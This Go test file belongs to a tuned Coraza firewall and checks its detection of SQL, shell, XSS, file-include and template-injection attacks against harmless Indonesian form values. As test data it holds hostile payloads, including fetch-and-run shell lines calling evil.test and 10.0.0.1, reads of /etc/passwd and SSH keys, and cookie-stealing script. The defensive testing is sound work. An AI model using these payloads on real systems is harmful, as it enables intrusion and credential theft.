package main

import (
	"bytes"
	"encoding/base64"
	"io/fs"
	"math/rand/v2"
	"net/http/httptest"
	"regexp"
	"slices"
	"strings"
	"testing"

	"aerish.com/coraza-waf/crs"
	"github.com/corazawaf/coraza/v3"
	"github.com/corazawaf/coraza/v3/experimental/plugins/plugintypes"
)

// After an update of CRS every rule of the lists must still be there and look the same.
// Without this the engine would silently use the original rules.
func TestEveryTunedRuleIsFound(t *testing.T) {
	files, err := tuneCRS(crs.FS)
	if err != nil {
		t.Fatal(err)
	}
	all := ""
	for path := range files.changed {
		content, err := fs.ReadFile(files, path)
		if err != nil {
			t.Fatal(err)
		}
		all += string(content)
	}
	for operator, ids := range tunedRules {
		if got := strings.Count(all, `"`+operator+" ") + strings.Count(all, `"`+operator+`"`); got < len(ids) {
			t.Errorf("%s stands in %d rules, want %d", operator, got, len(ids))
		}
	}
	if _, err := tuneCRS(changedCRS{}); err == nil {
		t.Error("a missing rule must be reported")
	}
}

type changedCRS struct{}

func (changedCRS) Open(name string) (fs.File, error) {
	return &memoryFile{Reader: bytes.NewReader([]byte("# nothing\n")), name: name, size: 10}, nil
}

func TestEvidence(t *testing.T) {
	cases := []struct {
		name   string
		ask    func(string) bool
		attack []string
		honest []string
	}{
		{"SQL", sqlEvidence,
			[]string{"' OR 1=1", "x') and ('1'='1", "1 union/**/select 2", "'; drop table users", "1;select pg_sleep(5)", "admin'--", "z'or email notnull--", "a'='", "1 and 1=1", "' || (select version())"},
			[]string{"Ma'ruf", "Nur'aini, S.Pd", "stok < 5", "R&D", "5 or 6 siswa", "it's \"fine\", isn't it?", "\"ujian nasional\" -2019", "Select a seat from the list; then update your profile", "<td colspan=\"2\">5</td>"}},
		{"shell", shellEvidence,
			[]string{"; cat /etc/passwd", "| id", "127.0.0.1;ps", "; chmod +x a.sh", "\nid", "$(whoami)", "`id`", "c''at /etc/passwd", "cat${IFS}/etc/passwd", "a;curl http://evil.test|sh", "/bin/ca? /etc/pass?d", "bash -c id", "env --version"},
			[]string{"Budi;Santoso", "Halo {{nama}}", "Halo ${nama}, saldo", "`npm install` lalu buka", "S&K berlaku; lihat brosur", "Visi &amp; Misi</h2>", "Semen & cat tembok", "Ganti jadwal\nset", "Pindah kelas\nw"}},
		{"markup", markupEvidence,
			[]string{"<img src=x onerror=alert(1)>", "<script>x</script>", "<a href=javascript:x>", "<iframe src=\"https://evil.test/\"></iframe>", "<iframe srcdoc=\"x\" src=\"https://www.youtube.com/embed/a\"></iframe>", "<p style=\"width:expression(x)\">"},
			[]string{"<p style=\"color: red\">Halo</p>", "<iframe src=\"https://www.youtube.com/embed/abc\" width=\"5\" allowfullscreen></iframe>", "<img src=\"data:image/png;base64,iVBORw0KGgo=\">", "a < b"}},
		{"include", includeEvidence,
			[]string{"http://evil.test/shell.txt?", "http://evil.test/x.php", "https://user:x@evil.test/", "gopher://x/"},
			[]string{"https://app.sekolah.sch.id/callback", "https://www.youtube.com/watch?v=abc", "openid https://www.googleapis.com/auth/x"}},
		{"braces", braceEvidence,
			[]string{"{cat,/etc/passwd}", "{ls,-la}", "{,ip,a}", "{id,}", "c{a,oun}t", ";{curl,10.0.0.1/x}|sh"},
			[]string{"{1,2,3}", "{4,5,...,9}", "{nama,kelas}", "{siswa{nama,kelas}}", "{jumlah,number}", "[a-z]{1,5}"}},
		{"calls", callEvidence,
			[]string{"eval(x)", "setTimeout ('x',1)", "new Function('x')", "import('//evil.test/x.js')", "fetch(`//evil.test`)"},
			[]string{"import { useState } from 'react'", "Import (CSV)", "return fetch(alamat)", "console.log(\"halo\")"}},
		{"inside", insideEvidence,
			[]string{"${7*7}", "${system('id')}", "$ {@phpinfo()}"},
			[]string{"Halo ${nama}", "${user.name}", "${ jumlah }"}},
	}
	for _, c := range cases {
		for _, v := range c.attack {
			if !c.ask(v) {
				t.Errorf("%s: no evidence in the attack %q", c.name, v)
			}
		}
		for _, v := range c.honest {
			if c.ask(v) {
				t.Errorf("%s: the honest value %q looks like an attack", c.name, v)
			}
		}
	}
}

// These expressions read whole bodies. When the table of one is full, the slow way costs up to
// two seconds for each megabyte. A repetition such as {0,60} fills it: every start of a match
// that is still possible is counted on its own.
func TestEvidenceKeepsItsTable(t *testing.T) {
	r := rand.New(rand.NewPCG(1, 2))
	for _, letters := range []string{"abc '\"", "ab ' ", "' or\"and-", "'\"or and()=1/*;--select union|&<>@!$.0-+%", "abcdefghijklmnopqrstuvwxyz '\"", "a;| $/`", "<a =\"on '", "{{a}}([ ", "%^& a-\\.|"} {
		b := make([]byte, 256<<10)
		for i := range b {
			b[i] = letters[r.IntN(len(letters))]
		}
		for name, q := range map[string]*quickExpr{
			"SQL": sqlShapes, "certain SQL": certainSQL, "from the list": fromTheList, "MongoDB": mongoShapes, "shell": shellShapes, "Windows": windowsShapes, "script": scriptShapes,
			"string": stringShapes, "braces": braceShapes, "template": templateCode, "call": callShapes, "inside": insideShapes, "include": includeShapes, "form in a field": formInField,
			"command": shellCommand, "started command": startedCommand, "words of commands": shellWords, "command of Windows": windowsCommand,
		} {
			table := newRxDFA(q.re.String(), false)
			if table == nil {
				t.Fatalf("%s has no table", name)
			}
			for part := range slices.Chunk(b, 16<<10) { // most of them match early
				if _, ok := table.match(string(part)); !ok {
					t.Errorf("%s: the table is full after random signs of %q", name, letters)
					break
				}
			}
			table.reset()
		}
	}
}

// The evidence is asked before the complete expression. That must not change an answer.
func TestTunedRulesAskInAnyOrder(t *testing.T) {
	waf := policyHandler(t, "block", "strict").waf()
	texts := []string{
		"", "Siti Aminah", "Ma'ruf", "Buku tulis 5 lembar, isi 3", "2026-12-29", "a@b.example", "{{nama}}", "<b>tebal</b>", "stok < 5 or stok > 9", "50% off",
		sqliText, "1' or '1'='1", "; cat /etc/passwd", "$(id)", "%3Cscript%3E", "<img src=x onerror=alert(1)>", "http://example.com/a?b=c", "é' or 1=1 -- é", "select * from users", "&& dir c:\\", "\xff' or 1=1",
	}
	for _, line := range readCorpus(t, "attack_requests.txt") {
		texts = append(texts, line.data)
	}
	for _, line := range readCorpus(t, "honest_requests.txt") {
		texts = append(texts, line.data)
	}
	content, err := fs.ReadFile(crs.FS, "@owasp_crs/REQUEST-942-APPLICATION-ATTACK-SQLI.conf")
	if err != nil {
		t.Fatal(err)
	}
	matches := 0
	for _, m := range regexp.MustCompile(`(?m)^SecRule .*"@rx (.+)" \\$`).FindAllStringSubmatch(string(content), -1) {
		rx, err := compileRX(plugintypes.OperatorOptions{Arguments: strings.ReplaceAll(m[1], `\"`, `"`)})
		if err != nil {
			t.Fatal(err)
		}
		op := &confirmedOperator{rx, sqlEvidence}
		tx := waf.NewTransaction()
		rxBegin(tx)
		for _, text := range texts {
			state := tx.(plugintypes.TransactionState)
			want := rx.Evaluate(state, text) && sqlEvidence(text)
			if want {
				matches++
			}
			if got := op.Evaluate(state, text); got != want {
				t.Errorf("%q: %v, want %v, expression %.80s", text, got, want, m[1])
			}
		}
		endTransaction(tx)
	}
	if matches < 100 {
		t.Errorf("only %d matches: the test proves little", matches)
	}
}

// godetect6: password and token fields were invisible to every SQL and HTML rule.
func TestPasswordFieldsAreInspected(t *testing.T) {
	waf, err := buildSiteWAF(site{Domain: crsTestHost, Mode: "block", Policy: "basic"}, "standard", "")
	if err != nil {
		t.Fatal(err)
	}
	send := func(contentType, body string) detectResult {
		r := httptest.NewRequest("POST", "https://"+crsTestHost+"/login", strings.NewReader(body))
		r.Header.Set("Content-Type", contentType)
		return serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "secret")
	}
	form, json := "application/x-www-form-urlencoded", "application/json"
	for body, kind := range map[string]string{
		"password=%27+OR+1%3D1--+-":                   form,
		"user%5Bpassword%5D=%27+OR+%271%27%3D%271":    form,
		"_token=1%27+UNION+SELECT+a,b+FROM+users--+-": form,
		"password=%3Cscript%3Ealert(1)%3C/script%3E":  form,
		`{"password":"' OR 1=1-- -"}`:                 json,
		`{"user":{"new_password":"' OR 1=1-- -"}}`:    json,
	} {
		if res := send(kind, body); !res.Blocked || (res.RuleID != "10000040" && res.RuleID != "10000041") {
			t.Errorf("%s: %+v", body, res)
		}
	}
	for body, kind := range map[string]string{
		"password=P%40%24%24w0rd%21%27--%3B%3Cx%3E":                             form,
		"password=1%27+or+2":                                                    form,
		`{"password":"a'b\"c;d|e","password_confirmation":"' or-Kuat\"<9>&$x"}`: json,
	} {
		if res := send(kind, body); res.Blocked {
			t.Errorf("honest password refused: %s: %+v", body, res)
		}
	}
	exempt := site{Domain: crsTestHost, Mode: "block", Policy: "basic", RuleExceptions: []ruleException{{RuleID: 10000040}}}
	r := httptest.NewRequest("POST", "https://"+crsTestHost+"/masuk", strings.NewReader("password=%27+OR+1%3D1--+-"))
	r.Header.Set("Content-Type", form)
	if res := serveSite(waf, exempt, r); res.Blocked {
		t.Errorf("the exception does not count: %+v", res)
	}
}

// Two things libinjection refuses although they are honest: a drawing of plain shapes and
// the first line of an XML document. What only resembles them must reach libinjection.
func TestHarmlessDrawingsAndXML(t *testing.T) {
	const line = `<?xml version="1.0" encoding="UTF-8"?>`
	for value, want := range map[string]string{
		`<b><svg viewBox="0 0 24 24"><path d="M4 4h9"/></svg> Peta</b>`:            `<b> Peta</b>`,
		`<SVG fill='none'><g><circle r="3"></circle></g><title>Peta</title></SVG>`: ``,
		line + `<siswa/>`:                      `<siswa/>`,
		"Data:\n<?xml version='1.0'?><siswa/>": "Data:\n<siswa/>",
	} {
		if got := withoutHarmlessMarkup(value); got != want {
			t.Errorf("%s\n got %s\nwant %s", value, got, want)
		}
	}
	for _, value := range []string{
		`<svg>`, `<svg><path d="M4 4"/>`,
		`<svg onload="alert(1)"></svg>`, `<svg><path d="M4 4" onclick="alert(1)"/></svg>`,
		`<svg/onload="alert(1)"></svg>`, `<svg><g onclick=alert(1)></g></svg>`,
		`<svg xmlns="http://www.w3.org/2000/svg"></svg>`,
		`<svg><use href="#a"/></svg>`, `<svg><path xlink:href="#a"/></svg>`,
		`<svg><a><text>Peta</text></a></svg>`, `<svg><set to="x"/></svg>`, `<svg><style>a</style></svg>`,
		`<svg><foreignObject></foreignObject></svg>`, `<svg><script>alert(1)</script></svg>`,
		// printed inside value="...", these leave the quotes
		`<svg>" onmouseover=alert(1) x="</svg>`, `<svg id=" onmouseover=alert(1) x="></svg>`,
		`<svg id='" onmouseover'></svg>`,
		`<?xml-stylesheet href="a.css"?>`, `<?xml:namespace prefix="t"?>`, `<?xml version="1.0" onload="alert(1)"?>`,
		`<p title="` + line, `<p>` + line, `" ` + line,
	} {
		if got := withoutHarmlessMarkup(value); got != value {
			t.Errorf("%s\n was changed to %s", value, got)
		}
	}
}

// An XML document in a text field passes. "strict" refuses it because ?> also ends PHP code.
func TestPastedXMLPasses(t *testing.T) {
	requests := []corpusRequest{
		{method: "POST", path: "/impor", kind: "form", data: `{"data":"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<siswa><nama>Aulia Putri Lestari</nama><kelas>VII A</kelas></siswa>"}`},
		{method: "POST", path: "/tugas", kind: "json", data: `{"jawaban":"Isi berkas saya:\n<?xml version=\"1.0\" encoding=\"utf-8\" standalone=\"yes\"?>\n<buku><judul>Laskar Pelangi</judul></buku>"}`},
	}
	for _, policy := range []string{"basic", "standard"} {
		waf, err := buildSiteWAF(site{Domain: crsTestHost, Mode: "block", Policy: policy}, "standard", "")
		if err != nil {
			t.Fatal(err)
		}
		for _, c := range requests {
			if res := serveCoraza(waf, okOrigin(), httptest.NewRecorder(), c.build(t), "honest"); res.Blocked {
				t.Errorf("%s: %s refused, rule %s", policy, c.data, res.RuleID)
			}
		}
	}
}

// The lists of files of CRS 930120 and 930130 against the places where such names stand.
func TestSecretFileNames(t *testing.T) {
	for list, cases := range map[string]map[string]bool{
		"lfi-os-files.data": {
			"/etc/passwd": true, "../../etc/passwd": true, ".env": true, "x/.env": true, ".env.production": true, "/app/.ENV": true,
			"config.json": true, "/proc/self/environ": true, "/var/www/html/index.php": true, "y/.git/config": true,
			"Catatan untuk semua wali kelas: 127.0.0.1; cat/etc/passwd": true, "Tolong buka file:/etc/passwd lalu kirim isinya ke saya": true,
			"Tolong lihat isi ~/.ssh/id_rsa di komputer sekolah kita ya": true,

			"config.environment": false, "https:/github.com/sekolah/aplikasi.git/": false, "/proc/simpan.php": false, "/sys/menu": false,
			"Ubah nilai di config.json lalu jalankan ulang aplikasinya ya": false, "Jangan unggah berkas .env ke server milik bersama ya": false,
			"Buka folder /var/www/aplikasi lalu jalankan php artisan migrate": false,
		},
		"restricted-files.data": {
			"/.env": true, "/.git/config": true, "/backup.sql.gz": true, "/.docker/config.json": true, "/config/config.yml": true, "/sftp-config.json": true, "/wp-config.php.bak": true,

			"/config.json": false, "/assets/config.json": false, "/grup/proyek.git/info/refs": false, "/foto.passport.jpg": false, "/proc/simpan.php": false, "/sys/menu": false,
		},
	} {
		op, err := newFileOperator(plugintypes.OperatorOptions{Arguments: list})
		if err != nil {
			t.Fatal(err)
		}
		waf, err := coraza.NewWAF(coraza.NewWAFConfig())
		if err != nil {
			t.Fatal(err)
		}
		tx := waf.NewTransaction().(plugintypes.TransactionState)
		for value, want := range cases {
			if got := op.Evaluate(tx, value); got != want {
				t.Errorf("%s: %q = %v, want %v", list, value, got, want)
			}
		}
	}
	if _, err := newFileOperator(plugintypes.OperatorOptions{Arguments: "none.data"}); err == nil {
		t.Error("a missing list must be reported")
	}
}

// What CRS 4.7.0 refused and an unchanged CRS 4.25 would let through.
func TestAttacksOfOlderCRS(t *testing.T) {
	for _, c := range []struct{ policy, target, cookie string }{
		{"basic", "/x?data=%26%20for%20%25a%20in%20(a,b,c)%20do%20cmd", ""},
		{"basic", "/x?data=%26%20if%20exist%20C:%5Cwin.ini%20type%20C:%5Cwin.ini", ""},
		{"basic", "/x?data=phpinfo();system('id')", ""},
		{"basic", "/x?data=eval%2528base64_decode%2528%2527cGhw%2527%2529%2529", ""},
		{"basic", "/", "tema=fopen%28%27%2Fetc%2Fpasswd%27%2C%27r%27%29"},
		{"basic", "/", "tema=java.lang.Runtime"},
		{"standard", "/x?file=.env", ""},
		{"standard", "/x?data=127.0.0.1%20%7C%20id", ""},
		{"standard", "/x?data=x;top", ""},
		{"standard", "/x?data=uname$u%20-a", ""},
		{"standard", "/", "tema=uname%24u%20-a"},
		{"standard", "/x?data=%250d%250aSet-Cookie:sesi=1", ""},
		{"standard", "/x?data=%3C?exec($_GET%5B0%5D)?%3E", ""},
		{"standard", "/x?data=1%20AND%20likelihood(1=1,0.5)", ""},
		{"standard", "/ormconfig.json", ""},
	} {
		if h := probeCookies(t, site{Policy: c.policy}, c.target, c.cookie); !h.block {
			t.Errorf("%s: %s %s passed (rules %v)", c.policy, c.target, c.cookie, h.rules)
		}
	}
	r := httptest.NewRequest("GET", "https://"+crsTestHost+"/video.mp4", nil)
	r.Header.Set("User-Agent", "Mozilla/5.0")
	r.Header.Set("Accept", "*/*")
	r.Header.Set("Request-Range", "bytes=0-,5-0,5-1,5-2,5-3,5-4,5-5")
	if res := serveCoraza(cachedTestWAF(t, site{Policy: "standard"}), okOrigin(), httptest.NewRecorder(), r, "secret"); !res.Blocked {
		t.Errorf("Request-Range passed: %+v", res)
	}
}

// CRS 920650 refuses the field _method, with which forms of Laravel and Rails send PUT.
func TestMethodFieldOfForms(t *testing.T) {
	form := func(method string) crsProbe {
		return crsProbe{"POST", "/siswa/12", "application/x-www-form-urlencoded", "_method=" + method + "&nama=Budi"}
	}
	for _, method := range []string{"PUT", "PATCH", "DELETE", "put", "POST"} {
		if res := runCRSProbe(t, site{Policy: "strict"}, form(method)); res.Blocked {
			t.Errorf("%s refused: %+v", method, res)
		}
	}
	for _, method := range []string{"TRACE", "CONNECT", "purge"} {
		if res := runCRSProbe(t, site{Policy: "standard"}, form(method)); !res.Blocked || res.RuleID != "920650" {
			t.Errorf("%s passed: %+v", method, res)
		}
	}
	if res := runCRSProbe(t, site{Policy: "standard", CRSAllowedMethods: []string{"GET", "POST"}}, form("DELETE")); !res.Blocked {
		t.Errorf("DELETE passed at a site that accepts only GET and POST: %+v", res)
	}
}

// Attributes of XML are read like its texts (GHSA-6jp8-c2w2-x7wr), and a photo in one is
// no attack.
func TestXMLAttributes(t *testing.T) {
	noise := make([]byte, 900)
	for i := range noise {
		noise[i] = byte(i*i*7 + i>>3)
	}
	photo := "data:image/png;base64," + base64.StdEncoding.EncodeToString(noise)
	send := func(doc string) detectResult {
		return runCRSProbe(t, site{Policy: "standard"}, crsProbe{"POST", "/layanan", "application/xml", `<?xml version="1.0" encoding="UTF-8"?>` + doc})
	}
	for _, value := range []string{"1 UNION SELECT username,password FROM users", "&lt;script&gt;alert(1)&lt;/script&gt;", "javascript:alert(document.cookie)", "; cat /etc/passwd", "../../etc/passwd", "phpinfo();"} {
		for _, doc := range []string{`<siswa nama="` + value + `"/>`, `<siswa><kelas id="1" nama="` + value + `">VII A</kelas></siswa>`} {
			if res := send(doc); !res.Blocked {
				t.Errorf("%s passed", doc)
			}
		}
	}
	for _, doc := range []string{
		`<siswa id="12" nama="Nur&apos;aini binti Ma&apos;ruf" alamat="Jl. Melati No. 5; RT 01/RW 02"><foto src="` + photo + `" alt="Foto (baru)"/></siswa>`,
		`<siswa><foto>` + photo + `</foto></siswa>`,
		`<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><soap:Body><nis xsi:type="xsd:string">10234</nis></soap:Body></soap:Envelope>`,
		`<rss version="2.0"><channel><enclosure url="https://sekolah.sch.id/foto.jpg" length="1200" type="image/jpeg"/></channel></rss>`,
	} {
		if res := send(doc); res.Blocked {
			t.Errorf("honest document refused by %s: %.120s", res.RuleID, doc)
		}
	}
}
